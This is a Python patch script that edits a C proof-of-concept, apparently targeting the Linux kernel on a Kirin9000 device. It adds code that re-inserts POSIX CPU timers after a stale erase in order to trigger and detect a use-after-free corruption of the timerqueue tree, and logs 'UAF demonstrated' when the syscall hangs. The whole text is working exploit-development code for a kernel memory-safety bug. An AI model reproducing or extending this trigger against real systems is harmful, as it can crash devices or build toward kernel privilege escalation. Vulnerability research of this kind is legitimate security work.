p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# thread-side: after the erase, inject a new node into the same (possibly
# corrupted) tqhead and report whether the kernel came back
s = s.replace('''    while (!g_rt_burn)
        sched_yield();
    /* burn our own CPU time so the timers actually expire */''',
'''    while (!g_rt_burn)
        sched_yield();

    /* ---- the discriminating step -------------------------------------
     * The stale erase has already run: it did
     *     ((struct cpu_timer *)node)->head = NULL;
     *     node->pc = node;                 (RB_CLEAR_NODE)
     * on whichever of our timers reused the victim slot, while that node
     * is still this thread's tqhead->rb_root.  Inserting another node now
     * makes timerqueue_add() walk from that self-referencing root, so a
     * corrupted tree either loops forever here (the syscall never returns)
     * or trips a BUG/WARN.  A clean return means no structural damage.
     * ---------------------------------------------------------------- */
    {
        struct sigevent ev2;
        struct itimerspec its2;
        memset(&ev2, 0, sizeof(ev2));
        ev2.sigev_notify = SIGEV_SIGNAL;
        ev2.sigev_signo = SIGRTMIN + 2;
        ev2.sigev_value.sival_int = REUSE_MAX - 1;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev2, &g_rt_extra) == 0) {
            memset(&its2, 0, sizeof(its2));
            its2.it_value.tv_nsec = 2000000L;
            g_inject_rc = timer_settime(g_rt_extra, 0, &its2, NULL);
            g_inject_errno = errno;
        } else {
            g_inject_rc = -1;
            g_inject_errno = errno;
        }
        /* also re-arm an existing node: timerqueue_del + timerqueue_add */
        if (g_rt[0]) {
            struct itimerspec its3;
            memset(&its3, 0, sizeof(its3));
            its3.it_value.tv_nsec = 4000000L;
            timer_settime(g_rt[0], 0, &its3, NULL);
        }
        g_inject_done = 1;
    }

    /* burn our own CPU time so the timers actually expire */''')

s = s.replace('''static volatile int g_rt_ready, g_rt_burn;''',
              '''static volatile int g_rt_ready, g_rt_burn;
static volatile int g_inject_done, g_inject_rc, g_inject_errno;
static timer_t g_rt_extra;''')

# parent side: wait for the injection with a deadline, then verdict
s = s.replace('''        g_rt_burn = 1;
        pthread_join(th, NULL);
        usleep(300000);''',
'''        g_rt_burn = 1;
        for (int w = 0; w < 300 && !g_inject_done; w++)
            usleep(10000);           /* 3 s deadline */
        if (!g_inject_done) {
            logf_("round%d: [+] HUNG: timer_settime never returned after the "
                  "erase -> tqhead is corrupted (UAF demonstrated)\\n", idx);
            fflush(stderr);
            return 2;
        }
        logf_("round%d: post-erase insert returned rc=%d errno=%d -> %s\\n", idx,
              g_inject_rc, g_inject_rc ? g_inject_errno : 0,
              g_inject_rc ? "insert REJECTED (tree inconsistent)"
                          : "insert OK, no structural damage");
        usleep(1500000);             /* let expiries walk the tree */''')

# the join would block if the thread is stuck in the kernel; skip it
s = s.replace('''        pthread_join(th, NULL);
        usleep(300000);''', '''        usleep(300000);''')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
